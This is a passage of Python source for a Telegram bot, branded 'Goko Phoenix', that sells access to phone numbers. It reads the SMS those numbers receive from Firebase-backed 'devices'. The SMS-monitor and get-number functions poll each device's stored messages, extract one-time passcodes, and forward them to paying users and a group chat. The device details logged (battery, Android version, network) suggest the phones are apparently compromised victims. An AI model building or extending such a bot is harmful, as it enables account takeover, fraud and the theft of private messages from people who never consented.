        rows = [[styled_button("👤 𝐒ᴇᴛ 𝐓ᴀʀɢᴇᴛ 𝐔sᴇʀ 𝐈ᴅ", "ma_single", "primary")]] + _quick_duration_rows("qall")
    elif sec == "gift_codes":
        rows = [
            [styled_button("➕ 𝐂ʀᴇᴀᴛᴇ 𝐆ɪғᴛ 𝐂ᴏᴅᴇ", "gw_new", "success"), styled_button("📋 𝐀ʟʟ 𝐆ɪғᴛ 𝐂ᴏᴅᴇs", "cb_gift_wizard", "primary")],
            [styled_button("🔍 𝐒ᴇᴀʀᴄʜ 𝐆ɪғᴛ 𝐂ᴏᴅᴇ", "sub:gc_search", "primary"), styled_button("🗑️ 𝐃ᴇʟᴇᴛᴇ 𝐆ɪғᴛ 𝐂ᴏᴅᴇ", "cb_gift_wizard", "danger")],
        ]
    elif sec == "menu_num":
        rows = [
            [styled_button("🖼️ 𝐒ᴇᴛ 𝐌ᴇɴᴜ 𝐏ʜᴏᴛᴏ", "bm_set_welcome", "success"), styled_button("🖼️ 𝐒ᴇᴛ 𝐍ᴜᴍʙᴇʀ 𝐏ʜᴏᴛᴏ", "bm_set_number", "success")],
            [styled_button("🔄 𝐑ᴇsᴇᴛ 𝐌ᴇɴᴜ", "bm_del_welcome", "danger"), styled_button("👁️ 𝐏ʀᴇᴠɪᴇᴡ 𝐌ᴇɴᴜ", "menu_home", "primary")],
        ]
    elif sec == "broadcast":
        rows = [[styled_button("📨 𝐒ᴇɴᴅ 𝐌ᴇssᴀɢᴇ (𝐀ʟʟ 𝐔sᴇʀs)", "adm_broadcast", "success")]]
    elif sec == "otp_grp":
        rows = [[styled_button("📋 𝐆ʀᴏᴜᴘ 𝐈ɴғᴏ", "sub:grp_info", "primary")]]
    elif sec == "add_fj":
        rows = [[styled_button("➕ 𝐀ᴅᴅ 𝐂ʜᴀɴɴᴇʟ / 𝐋ɪɴᴋ", "adm_add_fj", "success"), styled_button("📋 𝐕ɪᴇᴡ 𝐂ʜᴀɴɴᴇʟs", "ap:list_fj", "primary")]]
    elif sec == "list_fj":
        rows = [
            [styled_button("📢 𝐀ʟʟ 𝐂ʜᴀɴɴᴇʟs", "adm_list_fj", "primary"), styled_button("➕ 𝐀ᴅᴅ 𝐂ʜᴀɴɴᴇʟ", "adm_add_fj", "success")],
        ]
    elif sec == "admins":
        rows = [
            [styled_button("➕ 𝐀ᴅᴅ / 𝐑ᴇᴍᴏᴠᴇ 𝐀ᴅᴍɪɴ", "adm_manage_admin", "success")],
            [styled_button("📋 𝐀ʟʟ 𝐀ᴅᴍɪɴs", "sub:adm_all", "primary")],
        ]
    elif sec == "bal_reset":
        rows = [
            [styled_button("👤 𝐒ɪɴɢʟᴇ 𝐔sᴇʀ 𝐑ᴇsᴇᴛ", "ma_single", "primary"), styled_button("👥 𝐀ʟʟ 𝐔sᴇʀs 𝐑ᴇsᴇᴛ", "ma_reset_all_confirm", "danger")],
            [styled_button("💎 𝐏ᴏɪɴᴛs 𝐑ᴇsᴇᴛ", "sub:reset_pts", "danger")],
        ]
    elif sec == "user_mgr":
        rows = [
            [styled_button("👤 𝐀ʟʟ 𝐔sᴇʀs", "ap:all_users", "primary"), styled_button("🔎 𝐒ᴇᴀʀᴄʜ 𝐔sᴇʀ", "ap:search_u", "primary")],
            [styled_button("➕/➖ 𝐏ᴏɪɴᴛs", "adm_gift_pts", "success"), styled_button("⏱️ 𝐀ᴅᴅ 𝐓ɪᴍᴇ", "ma_single", "success")],
        ]
    elif sec == "all_users":
        rows = [[styled_button("📋 𝐀ʟʟ 𝐔sᴇʀs 𝐋ɪsᴛ", "sub:au_list", "primary"), styled_button("📊 𝐒ᴛᴀᴛs", "ap:stats", "primary")]]
    elif sec == "search_u":
        rows = [[styled_button("🆔 𝐒ᴇᴀʀᴄʜ 𝐁ʏ 𝐓ɢ 𝐈ᴅ", "adm_search_user", "primary")]]
    elif sec == "ban_unban":
        rows = [[styled_button("🔴/🟢 𝐁ᴀɴ / 𝐔ɴʙᴀɴ", "adm_ban", "danger")]]
    elif sec == "acc_ctrl":
        rows = [[styled_button("👤 𝐔sᴇʀ 𝐀ᴄᴄᴇss", "ma_single", "primary"), styled_button("👥 𝐀ʟʟ 𝐔sᴇʀs 𝐀ᴄᴄᴇss", "ap:gift_all", "primary")]]
    elif sec in ("plan_mgr", "u_plan"):
        rows = [[styled_button("📋 𝐀ʟʟ 𝐏ʟᴀɴs", "sub:pl_list", "primary")]]
    elif sec in ("exp_mgr", "u_exp"):
        rows = [[styled_button("➕ 𝐄xᴛᴇɴᴅ 𝐄xᴘɪʀʏ", "ma_single", "success")]] + _quick_duration_rows("qall")
    elif sec == "perms":
        rows = [[styled_button("📋 𝐕ɪᴇᴡ 𝐀ᴅᴍɪɴs", "sub:adm_all", "primary")]]
    elif sec in ("plogs", "glogs", "u_hist"):
        rows = [[styled_button("📋 𝐕ɪᴇᴡ 𝐑ᴇᴄᴇɴᴛ 𝐋ᴏɢs", "sub:logs_view", "primary"), styled_button("🗑️ 𝐂ʟᴇᴀʀ 𝐋ᴏɢs", "sub:logs_clear", "danger")]]
    elif sec == "bsettings":
        rows = [[styled_button("🖼️ 𝐒ᴛᴀʀᴛ 𝐏ʜᴏᴛᴏ", "bm_set_welcome", "primary"), styled_button("💾 𝐒ᴛᴀᴛs", "ap:stats", "success")]]
    elif sec == "maint":
        rows = [
            [styled_button("🔴 𝐌ᴀɪɴᴛᴇɴᴀɴᴄᴇ: 𝐎ɴ", "sub:mnt_on", "danger"), styled_button("🟢 𝐌ᴀɪɴᴛᴇɴᴀɴᴄᴇ: 𝐎ғғ", "sub:mnt_off", "success")],
            [styled_button("📝 𝐒ᴇᴛ 𝐌ᴇssᴀɢᴇ", "sub:mnt_msg", "primary")],
        ]
    rows.append(_back_btn())
    return InlineKeyboardMarkup(rows)


def fresh_banner_kb() -> InlineKeyboardMarkup:
    w_stat = "🟢 ON" if (IMG_SETTINGS.get("welcome_enabled", True) and os.path.exists(WELCOME_IMG_FILE)) else "🔴 OFF"
    n_stat = "🟢 ON" if (IMG_SETTINGS.get("number_enabled", True) and os.path.exists(NUMBER_IMG_FILE)) else "🔴 OFF"
    return InlineKeyboardMarkup([
        [styled_button(f"🖼 𝐒ᴇᴛ 𝐒ᴛᴀʀᴛ / 𝐌ᴇɴᴜ 𝐈ᴍɢ ({w_stat})", "bm_set_welcome", "success")],
        [styled_button("🗑 𝐑ᴇᴍᴏᴠᴇ 𝐒ᴛᴀʀᴛ / 𝐌ᴇɴᴜ 𝐈ᴍɢ", "bm_del_welcome", "danger")],
        [styled_button(f"📱 𝐒ᴇᴛ 𝐍ᴜᴍʙᴇʀ 𝐈ᴍɢ ({n_stat})", "bm_set_number", "success")],
        [styled_button("🗑 𝐑ᴇᴍᴏᴠᴇ 𝐍ᴜᴍʙᴇʀ 𝐈ᴍɢ", "bm_del_number", "danger")],
        _back_btn(),
    ])


def fresh_gift_list_kb() -> InlineKeyboardMarkup:
    rows = []
    for gcode, info in list(GIFT_CODES_DB.items()):
        if not isinstance(info, dict):
            continue
        is_active = info.get("active", True) and info.get("uses_left", 0) > 0
        stat_icon = "🟢" if is_active else "🔴"
        rows.append([
            styled_button(f"🎫 {gcode}", f"gw_info:{gcode}", "primary"),
            styled_button("🗑", f"gw_del:{gcode}", "danger"),
            styled_button(stat_icon, f"gw_tog:{gcode}", "success" if is_active else "danger"),
        ])
    rows.append([styled_button("➕ 𝐂ʀᴇᴀᴛᴇ 𝐍ᴇᴡ 𝐀ᴄᴄᴇss 𝐂ᴏᴅᴇ", "gw_new", "success")])
    rows.append(_back_btn())
    return InlineKeyboardMarkup(rows)


def refer_screen_kb(user_id: int) -> InlineKeyboardMarkup:
    bot_u = BOT_USERNAME.lstrip("@")
    ref_p = f"https://t.me/{bot_u}?start=refp_{user_id}"
    ref_t = f"https://t.me/{bot_u}?start=reft_{user_id}"
    share_p = f"https://t.me/share/url?url={ref_p}&text=Join%20{BOT_NAME}%20for%20+{REFERRAL_POINTS}%20Points!"
    share_t = f"https://t.me/share/url?url={ref_t}&text=Join%20{BOT_NAME}%20for%20+{REFERRAL_MINUTES}m%20Access!"
    return InlineKeyboardMarkup([
        [_url_button("𝐏ᴏɪɴᴛs 𝐒ʜᴀʀᴇ 𝐋ɪɴᴋ", share_p, "primary")],
        [_url_button("𝐓ɪᴍᴇ 𝐒ʜᴀʀᴇ 𝐋ɪɴᴋ", share_t, "primary")],
        [styled_button("🏠 𝐌ᴀɪɴ 𝐌ᴇɴᴜ", "menu_home", "danger")],
    ])


DEVICES_PER_PAGE = 6


def device_list_kb(devices: Dict[str, dict], mode: str = "online", page: int = 0):
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    start = page * DEVICES_PER_PAGE
    page_items = items[start:start + DEVICES_PER_PAGE]
    rows = []
    for cid, info in page_items:
        phone = str(info.get("phone") or "").strip()
        label = f"🟢 {cid}"
        if phone and phone not in ("—", "N/A"):
            label += f"  |  {phone}"
        rows.append([styled_button(label[:60], f"dev:{cid}", "success")])
    nav = []
    if page > 0:
        nav.append(styled_button("◀️ PREV", f"devpage:{page-1}", "primary"))
    nav.append(styled_button(f"📄 {page+1}/{total_pages}", "noop"))
    if page < total_pages - 1:
        nav.append(styled_button("NEXT ▶️", f"devpage:{page+1}", "primary"))
    rows.append(nav)
    rows.append([styled_button("🔄 REFRESH", "device_list", "primary")])
    rows.append(_home_btn())
    return InlineKeyboardMarkup(rows)


def device_actions_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [
            styled_button("📨 𝐒ᴍs 𝐇ɪsᴛᴏʀʏ", f"sms:{device_id}", "primary"),
            styled_button("🎲 𝐍ᴇxᴛ 𝐍ᴜᴍʙᴇʀ", "generate_number", "success"),
        ],
        [styled_button("⚠️ 𝐑ᴇᴘᴏʀᴛ 𝐍ᴜᴍʙᴇʀ — 𝐎ᴛᴘ 𝐍ᴏᴛ 𝐖ᴏʀᴋɪɴɢ", f"report:{device_id}", "primary")],
        [
            styled_button("⬅️ 𝐁ᴀᴄᴋ", "device_list", "primary"),
            styled_button("🏠 𝐌ᴀɪɴ 𝐌ᴇɴᴜ", "menu_home", "danger"),
        ],
    ])


def sms_view_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [
            styled_button("🔄 𝐑ᴇғʀᴇsʜ", f"sms_refresh:{device_id}", "primary"),
            styled_button("⚠️ 𝐑ᴇᴘᴏʀᴛ 𝐍ᴜᴍʙᴇʀ", f"report:{device_id}", "danger"),
        ],
        [
            styled_button("⬅️ 𝐁ᴀᴄᴋ", f"dev:{device_id}", "primary"),
            styled_button("🏠 𝐌ᴀɪɴ 𝐌ᴇɴᴜ", "menu_home", "danger"),
        ],
    ])


# ============================================================
# WELCOME, FORCE JOIN & ACCESS GUARDS
# ============================================================
def build_welcome_caption(first_name: str, user_id: int) -> str:
    safe_name = html_escape((first_name or "User").strip())
    remaining = format_remaining_time(user_id)
    pts = get_user_points(user_id)
    refs = _ensure_user_record(user_id).get("referral_count", 0)
    return (
        "┌──────────────────────┐\n"
        f"│ 𝐆ᴏᴋᴏ 乂 𝐏ʜᴏᴇɴɪx 𓆲 │\n"
        "└──────────────────────┘\n\n"
        f"{pe('✅')} 𝐒ᴛᴀᴛᴜs ➜ 𝐀ᴄᴛɪᴠᴇ\n\n"
        f"{pe('➤')} 𝐖ᴇʟᴄᴏᴍᴇ ➜ ⏤‌‌{safe_name}\n"
        f"{pe('➤')} 𝐁ᴀʟᴀɴᴄᴇ ➜ ₹{pts}\n"
        f"{pe('➤')} 𝐀ᴄᴄᴇss 𝐓ɪᴍᴇ ➜ {remaining}\n"
        f"{pe('👑')} 𝐑ᴇғᴇʀʀᴀʟs ➜ {refs}\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        f"{pe('👉')} 𝐓ᴀᴘ 𝐆ᴇᴛ 𝐍ᴜᴍʙᴇʀ 𝐁ᴇʟᴏᴡ"
    )


def build_refer_caption(user_id: int) -> str:
    bot_u = BOT_USERNAME.lstrip("@")
    ref_p = f"https://t.me/{bot_u}?start=refp_{user_id}"
    ref_t = f"https://t.me/{bot_u}?start=reft_{user_id}"
    refs = _ensure_user_record(user_id).get("referral_count", 0)
    return (
        f"{pe('🚨')} 𝐂ʜᴏᴏsᴇ 𝐘ᴏᴜʀ 𝐑ᴇғᴇʀʀᴀʟ 𝐋ɪɴᴋ {pe('🚨')}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"{pe('⚡')} +{REFERRAL_POINTS} 𝐏ᴏɪɴᴛs 𝐋ɪɴᴋ\n"
        f"<code>{ref_p}</code>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"{pe('⚡')} +{REFERRAL_MINUTES}ᴍ 𝐓ɪᴍᴇ 𝐋ɪɴᴋ\n"
        f"<code>{ref_t}</code>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"{pe('🏆')} 𝐒ᴜᴄᴄᴇssғᴜʟ 𝐑ᴇғᴇʀʀᴀʟs: {refs} {pe('🏆')}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"{pe('💎')} 𝐈ɴᴠɪᴛᴇ 𝐌ᴏʀᴇ. 𝐄ᴀʀɴ 𝐌ᴏʀᴇ! {pe('💎')}"
    )


def build_private_db_text() -> str:
    pend = len(PRIVATE_DB_DATA.get("pending", {}))
    appr = len(PRIVATE_DB_DATA.get("approved", {}))
    return (
        "╭━━━「 🔥 𝐏ʀɪᴠᴀᴛᴇ 𝐃𝐁 」━━━╮\n\n"
        "┌──────────────────────┐\n"
        "│ 🔥 𝐀ᴅᴅ 𝐏ʀɪᴠᴀᴛᴇ 𝐅ɪʀᴇʙᴀsᴇ\n"
        "└──────────────────────┘\n\n"
        "┌─「 📋 𝐑ᴇǫᴜᴇsᴛ 𝐒ʏsᴛᴇᴍ 」\n"
        "├─ ➊ 𝐒ᴜʙᴍɪᴛ 𝐅ɪʀᴇʙᴀsᴇ 𝐑ᴇǫᴜᴇsᴛ\n"
        "├─ ➋ 𝐒ᴇɴᴅ 𝐑ᴇǫᴜᴇsᴛ 𝐓ᴏ 𝐀ᴅᴍɪɴ\n"
        "├─ ➌ 𝐀ᴅᴍɪɴ 𝐑ᴇᴠɪᴇᴡ\n"
        "├─ ➍ 𝐀ᴘᴘʀᴏᴠᴇ / 𝐑ᴇᴊᴇᴄᴛ\n"
        "└─ ➎ 𝐔sᴇʀ 𝐍ᴏᴛɪғɪᴄᴀᴛɪᴏɴ\n"
        "└──────────────────────\n\n"
        f"📥 Pending: <code>{pend}</code>  |  ✅ Approved: <code>{appr}</code>\n"
        "╰━━━━━━━━━━━━━━━━━━━━╯"
    )


async def _is_user_joined_all(bot, uid: int) -> bool:
    if uid in ADMIN_IDS or not REQUIRED_CHANNELS:
        return True
    for ch in REQUIRED_CHANNELS:
        cid = ch.get("id") if isinstance(ch, dict) else ch
        try:
            member = await bot.get_chat_member(chat_id=cid, user_id=uid)
            if member.status in ("left", "kicked"):
                return False
        except Exception:
            return False
    return True


async def _require_access(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    uid = update.effective_user.id
    if uid in banned_users and uid not in ADMIN_IDS:
        await update.effective_message.reply_text("🚫 <b>Yᴏᴜ ᴀʀᴇ ʙᴀɴɴᴇᴅ ꜰʀᴏᴍ ᴜꜱɪɴɢ ᴛʜɪꜱ ʙᴏᴛ.</b>", parse_mode="HTML")
        return False
    if maintenance_mode and uid not in ADMIN_IDS:
        await update.effective_message.reply_text(MAINT_MSG, parse_mode="HTML")
        return False
    if not await _is_user_joined_all(context.bot, uid):
        rows = []
        for ch in REQUIRED_CHANNELS:
            label = ch.get("label") or ch.get("id")
            url = ch.get("url") or f"https://t.me/{str(ch.get('id', '')).lstrip('@')}"
            rows.append([_url_button(f"📢 Jᴏɪɴ {label}", url, "primary")])
        rows.append([styled_button("✅ Vᴇʀɪꜰʏ Jᴏɪɴᴇᴅ", "force_verify", "success")])
        await update.effective_message.reply_text(
            "🚨 <b>Jᴏɪɴ Rᴇǫᴜɪʀᴇᴅ Cʜᴀɴɴᴇʟꜱ Fɪʀꜱᴛ!</b>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(rows),
        )
        return False
    if not has_access(uid):
        refer_link = f"https://t.me/{BOT_USERNAME.lstrip('@')}?start=ref_{uid}"
        await update.effective_message.reply_text(
            "⏳ <b>Nᴏ Aᴄᴛɪᴠᴇ Aᴄᴄᴇꜱꜱ / Bᴀʟᴀɴᴄᴇ!</b>\n"
            f"💳 <b>1 Number = {FIRST_OTP_COST} Pts</b>\n"
            f"👥 <b>Refer & Earn</b> se <code>+{REFERRAL_MINUTES}M</code> & <code>+{REFERRAL_POINTS} Pts</code> payein!\n"
            f"🔗 <code>{refer_link}</code>",
            parse_mode="HTML",
        )
        return False
    return True


async def _send_main_menu(context, chat_id: int, first_name: str, uid: int):
    await context.bot.send_message(
        chat_id=chat_id,
        text=build_welcome_caption(first_name, uid),
        parse_mode="HTML",
        reply_markup=main_inline_menu_kb(uid),
        disable_web_page_preview=True,
    )


# ============================================================
# SMS MONITOR (USER + AUTO-FORWARD TO OTP GROUP)
# ============================================================
def _msg_fingerprint(ts_key: str, m: dict) -> str:
    sender = _extract_msg_sender(m)
    body = _extract_msg_body(m)
    tval = ""
    if isinstance(m, dict):
        for k in ("time", "timestamp", "receivedTime", "sentTime", "dateTime", "createdAt"):
            v = m.get(k)
            if v is not None and str(v).strip():
                tval = str(v).strip()
                break
    return f"{ts_key}|{sender}|{body}|{tval}"


async def _delete_monitor_messages(bot, uid: int, chat_id: int, message_ids=None):
    state = sms_monitor_state.get(uid, {})
    ids = list(message_ids if message_ids is not None else state.get("sent_message_ids", []))
    for message_id in ids:
        try:
            await bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception:
            pass
    if message_ids is None:
        state["sent_message_ids"] = []


def touch_sms_monitor(uid: int):
    state = sms_monitor_state.get(uid)
    if state:
        state["last_activity"] = time.monotonic()


def stop_sms_monitor(uid: int):
    task = sms_monitor_tasks.pop(uid, None)
    state = sms_monitor_state.get(uid)
    if state:
        bot = state.get("bot")
        chat_id = state.get("chat_id")
        if bot and chat_id:
            msg_ids = list(state.get("sent_message_ids", []))
            if msg_ids:
                asyncio.create_task(_delete_monitor_messages(bot, uid, chat_id, msg_ids))
    if task and not task.done():
        task.cancel()
    sms_monitor_state.pop(uid, None)


async def _sms_monitor_loop(bot, uid: int, chat_id: int, device_id: str,
                             unlimited: bool = False, baseline_fingerprints=None,
                             fb_url: str = "", state: dict = None,
                             phone: str = "", username: str = "", first_name: str = ""):
    global TOTAL_OTPS_SENT
    started = time.monotonic()
    seen_fps = set(baseline_fingerprints or ())
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        tag, real_cid = _parse_prefixed(device_id)
        resolved_fb_url = fb_url or (state or {}).get("fb_url") or _find_fb_url_by_tag(uid, tag)
        if not resolved_fb_url:
            return
        url_query = build_fb_endpoint(resolved_fb_url, f"messages/{real_cid}", query='orderBy="$key"&limitToLast=50')
        url_plain = build_fb_endpoint(resolved_fb_url, f"messages/{real_cid}")

        while True:
            if not unlimited and (time.monotonic() - started >= SMS_MONITOR_DURATION):
                break
            cur = sms_monitor_state.get(uid)
            if cur is None or cur is not state:
                break
            if unlimited and uid not in ADMIN_IDS:
                if (time.monotonic() - cur.get("last_activity", started)) >= SMS_MONITOR_IDLE_TIMEOUT:
                    break
            if uid not in ADMIN_IDS and not has_access(uid):
                break

            data, status, _ = await fb_get_json(session, url_query, retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                data, status, _ = await fb_get_json(session, url_plain, retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                await asyncio.sleep(SMS_MONITOR_INTERVAL)
                continue

            pairs = _newest_with_keys(data, limit=50)
            cur_fps = [(k, m, _msg_fingerprint(k, m)) for k, m in pairs]
            new_msgs = [(k, m, fp) for k, m, fp in cur_fps if fp not in seen_fps]
            new_msgs.sort(key=lambda x: str(x[0]))

            for ts_key, m, fp in new_msgs:
                sender = _extract_msg_sender(m)
                body = _extract_msg_body(m) or "(no message body)"
                when = _extract_msg_time(m, ts_key).replace(" | ", " • ")
                otp = _extract_otp(body)
                service = detect_service_name(sender, body)
                if otp:
                    TOTAL_OTPS_SENT += 1

                user_alert_html = format_user_otp_alert(
                    service=service,
                    phone=phone,
                    when=when,
                    body=body,
                    otp=otp,
                )
                group_alert_html = format_live_sms_alert(
                    uid=uid,
                    username=username,
                    first_name=first_name,
                    service=service,
                    device_id=real_cid,
                    phone=phone,
                    when=when,
                    body=body,
                    otp=otp,
                )
                try:
                    sent = await bot.send_message(
                        chat_id=chat_id,
                        text=user_alert_html,
                        parse_mode="HTML",
                        disable_web_page_preview=True,
                    )
                    seen_fps.add(fp)
                    st = sms_monitor_state.get(uid)
                    if st is not None and st is cur:
                        st.setdefault("sent_message_ids", []).append(sent.message_id)
                except Exception as exc:
                    logger.error("[SMS MONITOR] notify error: %s", exc)

                # AUTO-FORWARD to OTP Group with direct Bot button
                try:
                    await bot.send_message(
                        chat_id=DISCUSS_GC_ID,
                        text=group_alert_html,
                        parse_mode="HTML",
                        disable_web_page_preview=True,
                        reply_markup=otp_forward_kb(),
                    )
                except Exception as exc:
                    logger.warning("[SMS MONITOR] group forward error: %s", exc)

            if len(seen_fps) > 500:
                seen_fps = {fp for _, _, fp in cur_fps}
            await asyncio.sleep(SMS_MONITOR_INTERVAL)
    except asyncio.CancelledError:
        raise
    except Exception as exc:
        logger.error("[SMS MONITOR] crashed uid=%s: %s", uid, exc)
    finally:
        try:
            await session.close()
        except Exception:
            pass
        if state and state.get("sent_message_ids"):
            asyncio.create_task(_delete_monitor_messages(bot, uid, chat_id, list(state.get("sent_message_ids", []))))
        if sms_monitor_state.get(uid) is state:
            sms_monitor_state.pop(uid, None)
            sms_monitor_tasks.pop(uid, None)


def start_sms_monitor(bot, uid: int, chat_id: int, device_id: str,
                       unlimited: bool = False, baseline_fingerprints=None,
                       fb_url: str = "", phone: str = "", username: str = "", first_name: str = ""):
    stop_sms_monitor(uid)
    now = time.monotonic()
    state = {
        "device_id": device_id,
        "chat_id": chat_id,
        "sent_message_ids": [],
        "bot": bot,
        "unlimited": unlimited,
        "baseline_fingerprints": set(baseline_fingerprints or ()),
        "fb_url": fb_url,
        "last_activity": now,
    }
    sms_monitor_state[uid] = state
    sms_monitor_tasks[uid] = asyncio.create_task(
        _sms_monitor_loop(
            bot, uid, chat_id, device_id,
            unlimited=unlimited,
            baseline_fingerprints=baseline_fingerprints,
            fb_url=fb_url,
            state=state,
            phone=phone,
            username=username,
            first_name=first_name,
        )
    )


# ============================================================
# COMMANDS & GET NUMBER
# ============================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    uid = user.id
    first_name = user.first_name or "User"
    username = user.username or ""

    rec = _ensure_user_record(uid)
    rec["username"] = username
    rec["first_name"] = first_name
    _save_referral_db()

    is_new = uid not in known_users
    if is_new:
        known_users.add(uid)
        _save_users()
        uname_disp = f"@{html_escape(username)}" if username else "ɴᴏɴᴇ"
        join_dt = datetime.now().strftime("%d-%m-%Y | %I:%M:%S %p")
        alert = (
            "┌──『 🔔 𝐍ᴇᴡ 𝐔sᴇʀ 𝐉ᴏɪɴᴇᴅ 』──┐\n\n"
            f"➤ 👤 𝗡𝗔𝗠𝗘 : {html_escape(first_name)}\n"
            f"➤ 🆔 𝗨𝗦𝗘𝗥 𝗜𝗗 : <code>{uid}</code>\n"
            f"➤ 🔗 𝗨𝗦𝗘𝗥𝗡𝗔𝗠𝗘 : {uname_disp}\n"
            f"➤ ⏱️ 𝗧𝗜𝗠𝗘 : {join_dt}\n"
            f"➤ 📊 𝗧𝗢𝗧𝗔𝗟 𝗨𝗦𝗘𝗥𝗦 : {len(known_users)}\n\n"
            "└─────────────────────────┘"
        )
        for adm in ADMIN_IDS:
            try:
                await context.bot.send_message(chat_id=adm, text=alert, parse_mode="HTML")
            except Exception:
                pass

    if update.message and update.message.text and " " in update.message.text:
        arg = update.message.text.split(maxsplit=1)[1].strip()
        if arg.startswith(("refp_", "reft_", "ref_")):
            try:
                rtype = "time" if arg.startswith("reft_") else "points"
                referrer_id = int(arg.split("_", 1)[1])
                res = await process_referral(referrer_id, uid, reward_type=rtype)
                if res.get("success"):
                    try:
                        await context.bot.send_message(
                            chat_id=referrer_id,
                            text=(
                                "<blockquote>"
                                "🎉 <b>REFERRAL SUCCESS</b>\n\n"
                                f"👤 {html_escape(first_name)} joined using your link\n"
                                f"🎁 <b>REWARD:</b> {res.get('reward_label')}"
                                "</blockquote>"
                            ),
                            parse_mode="HTML",
                        )
                    except Exception:
                        pass
            except (ValueError, TypeError):
                pass

    # Remove any old bottom ReplyKeyboard so only the clean inline menu shows
    try:
        rm_msg = await update.message.reply_text("⚡", reply_markup=ReplyKeyboardRemove())
        await rm_msg.delete()
    except Exception:
        pass

    if not await _is_user_joined_all(context.bot, uid):
        rows = []
        for ch in REQUIRED_CHANNELS:
            label = ch.get("label") or ch.get("id")
            url = ch.get("url") or f"https://t.me/{str(ch.get('id', '')).lstrip('@')}"
            rows.append([_url_button(f"📢 Jᴏɪɴ {label}", url, "primary")])
        rows.append([styled_button("✅ Vᴇʀɪꜰʏ Jᴏɪɴᴇᴅ", "force_verify", "success")])
        await update.message.reply_text(
            "🚨 <b>Jᴏɪɴ Rᴇǫᴜɪʀᴇᴅ Cʜᴀɴɴᴇʟꜱ Fɪʀꜱᴛ!</b>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(rows),
        )
        return

    await _send_main_menu(context, update.effective_chat.id, first_name, uid)


async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS:
        return
    context.user_data.pop("ma_step", None)
    await refresh_all_firebase_devices()
    await update.message.reply_text(
        _build_owner_panel_text(),
        parse_mode="HTML",
        reply_markup=admin_panel_kb(),
    )


async def _trigger_get_number(target_msg, context: ContextTypes.DEFAULT_TYPE,
                              uid: int, chat_id: int, username: str = "", first_name: str = "",
                              edit_msg=None):
    # Deduct 2 points per number if user is not admin and has no time-based access
    if uid not in ADMIN_IDS and get_remaining_seconds(uid) <= 0:
        if get_user_points(uid) < FIRST_OTP_COST:
            await target_msg.reply_text(
                f"❌ <b>Insufficient Points!</b>\n💳 1 Number = <code>{FIRST_OTP_COST} Pts</code>\n"
                f"👥 Refer friends for <code>+{REFERRAL_MINUTES}M</code> & <code>+{REFERRAL_POINTS} Pts</code>!",
                parse_mode="HTML",
            )
            return
        add_user_points(uid, -FIRST_OTP_COST)

    await refresh_all_firebase_devices()
    devices = dict(global_device_cache.get("devices") or {})
    if not devices:
        await target_msg.reply_text("⚠️ <b>Nᴏ ᴀᴄᴛɪᴠᴇ ᴏɴʟɪɴᴇ ᴅᴇᴠɪᴄᴇꜱ ꜰᴏᴜɴᴅ ʀɪɢʜᴛ ɴᴏᴡ.</b>", parse_mode="HTML")
        return

    device_id, info = random.choice(list(devices.items()))
    sess = user_sessions.setdefault(uid, {})
    sess["devices"] = {device_id: info}
    sess["current_device"] = device_id
    sess["mode"] = "online"

    real_cid = info.get("real_cid", device_id)
    phone = info.get("phone") or "N/A"
    tag = info.get("fb_tag", "?")
    raw = info.get("raw") or {}
    network = raw.get("network") or raw.get("operator") or "—"
    android = raw.get("android") or raw.get("androidVersion") or raw.get("os") or "—"
    battery = raw.get("battery") or raw.get("batteryLevel") or "—"
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"

    baseline_fps = set()
    try:
        pairs = await fetch_last_sms(info.get("fb_url", ""), real_cid, limit=50)
        baseline_fps = {_msg_fingerprint(k, m) for k, m in pairs}
    except Exception:
        pass

    start_sms_monitor(
        context.bot,
        uid,
        chat_id,
        device_id,
        unlimited=True,
        baseline_fingerprints=baseline_fps,
        fb_url=info.get("fb_url", ""),
        phone=str(phone),
        username=username,
        first_name=first_name,
    )

    msg_text = format_device_info_card(info, uid, "05:00")
    if edit_msg is not None:
        try:
            await edit_msg.edit_message_text(
                msg_text,
                parse_mode="HTML",
                reply_markup=device_actions_kb(device_id, "online"),
            )
            return
        except Exception:
            pass
    await target_msg.reply_text(
        msg_text,
        parse_mode="HTML",
        reply_markup=device_actions_kb(device_id, "online"),
    )


# ============================================================
# TEXT INPUT HANDLER (FOR PROMPTS ONLY — NO BOTTOM KEYBOARD)
# ============================================================
async def handle_text_inputs(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg = update.message
    if not msg or not msg.text:
        return
    text = msg.text.strip()
    uid = update.effective_user.id
    step = context.user_data.get("ma_step")
    if not step:
        return

    if step == "dep_utr":
        if not re.fullmatch(r"\d{10}", text):
            await msg.reply_text(
                "❌ <b>Iɴᴠᴀʟɪᴅ UTR Nᴜᴍʙᴇʀ!</b>\n\n"
                "Kʀɪᴘʏᴀ sɪʀғ ᴇxᴀᴄᴛ <b>10 ᴅɪɢɪᴛs</b> (ɴᴜᴍʙᴇʀs) ᴡᴀʟᴀ UTR ʙʜᴇᴊᴇɪɴ.\n"
                "Example: <code>1234567890</code>",
                parse_mode="HTML",
            )
            return
        context.user_data["pending_utr"] = text
        context.user_data["ma_step"] = "dep_ss"
        await msg.reply_text(
            f"✅ <b>UTR Aᴄᴄᴇᴘᴛᴇᴅ:</b> <code>{text}</code>\n\n"
